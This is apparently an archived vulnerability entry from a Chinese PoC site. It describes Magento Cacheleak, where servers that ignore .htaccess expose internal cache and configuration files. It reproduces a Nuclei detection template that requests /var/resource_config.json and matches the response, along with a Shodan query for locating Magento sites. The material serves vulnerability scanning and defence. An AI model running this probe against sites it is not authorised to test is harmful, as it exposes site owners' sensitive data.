---
title: 'magento-cacheleak: Magento Cacheleak'
cve: ''
severity: 高危
type: ''
vendor: magento
product: Magento Cacheleak
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-cacheleak.yaml
biupoc_url: https://poc.biu.life/ti/N7IKpUJdP6dGWbi42-zRYYx95EgwJY0ZlqUhYBROQEZism8SoKllhkCFbTtDIISUbg
references:
- https://www.acunetix.com/vulnerabilities/web/magento-cacheleak/
- https://github.com/ByteInternet/hypernode-docs-next/blob/master/docs/best-practices/security/how-to-secure-magento-cacheleak.md
- https://magentary.com/kb/securing-magento-cacheleak/
- https://zenocloud.io/blog/securing-magento-from-cacheleak-backupleak-and-sessionleak/
- https://royduineveld.nl/magento-cacheleak-exploit/
- https://stackoverflow.com/questions/49687940/cacheleak-vulnerability-magento-var-folder-issue
- https://magento.stackexchange.com/questions/99240/var-htaccess-not-activating-cacheleak-vulnerability
- https://s4e.io/tools/magento-cacheleak-information-disclosure-scanner
- https://blog.frosit.nl/asciicasts/magento/security/2017/07/01/magento-cacheleak-check.html
- https://www.magereport.com/
---

# magento-cacheleak: Magento Cacheleak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N7IKpUJdP6dGWbi42-zRYYx95EgwJY0ZlqUhYBROQEZism8SoKllhkCFbTtDIISUbg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Magento Cacheleak
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Magento Cacheleak is an implementation vulnerability, result of bad implementation of web-server configuration for Magento platform. Magento was developed to work under the Apache web-server which natively works with .htaccess files, so all needed configuration directives specific for various internal Magento folders were placed in .htaccess files. When Magento is installed on web servers that are ignoring .htaccess files (such as nginx), an attacker can get access to internal Magento folders (such as the Magento cache directory) and extract sensitive information from cache files.

## PoC

```yaml
id: magento-cacheleak

info:
  name: Magento Cacheleak
  author: TechbrunchFR
  severity: high
  description: Magento Cacheleak is an implementation vulnerability, result of bad implementation of web-server configuration for Magento platform. Magento was developed to work under the Apache web-server which natively works with .htaccess files, so all needed configuration directives specific for various internal Magento folders were placed in .htaccess files.  When Magento is installed on web servers that are ignoring .htaccess files (such as nginx), an attacker can get access to internal Magento folders (such as the Magento cache directory) and extract sensitive information from cache files.
  reference:
    - https://support.hypernode.com/en/best-practices/security/how-to-secure-magento-cacheleak
    - https://www.acunetix.com/vulnerabilities/web/magento-cacheleak/
    - https://royduineveld.nl/magento-cacheleak-exploit/
  classification:
    cpe: cpe:2.3:a:magento:magento:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: magento
    product: magento
    shodan-query: http.component:"Magento"
  tags: magento,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/var/resource_config.json'

    # Based on royduineveld.nl blogpost, was not tested against a vulnerable Magento site
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "media_directory"
          - "allowed_resources"
        part: body

      - type: word
        words:
          - "application/json"
        part: header
# digest: 4b0a00483046022100d78a231d31debe4c9b8d10e72fdbe40897cf5fb284261c0425d1aa207b27db76022100f2524027ab9d6402f68460d2c94990a5dc2555c63c3281cf0ac3913ad4a36089:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_magento-cacheleak-magento-cacheleak.yaml`](../../pocs/2025/2025_magento-cacheleak-magento-cacheleak.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/magento/magento-cacheleak.yaml
- https://www.acunetix.com/vulnerabilities/web/magento-cacheleak/
- https://github.com/ByteInternet/hypernode-docs-next/blob/master/docs/best-practices/security/how-to-secure-magento-cacheleak.md
- https://magentary.com/kb/securing-magento-cacheleak/
- https://zenocloud.io/blog/securing-magento-from-cacheleak-backupleak-and-sessionleak/
- https://royduineveld.nl/magento-cacheleak-exploit/
- https://stackoverflow.com/questions/49687940/cacheleak-vulnerability-magento-var-folder-issue
- https://magento.stackexchange.com/questions/99240/var-htaccess-not-activating-cacheleak-vulnerability
- https://s4e.io/tools/magento-cacheleak-information-disclosure-scanner
- https://blog.frosit.nl/asciicasts/magento/security/2017/07/01/magento-cacheleak-check.html
- https://www.magereport.com/
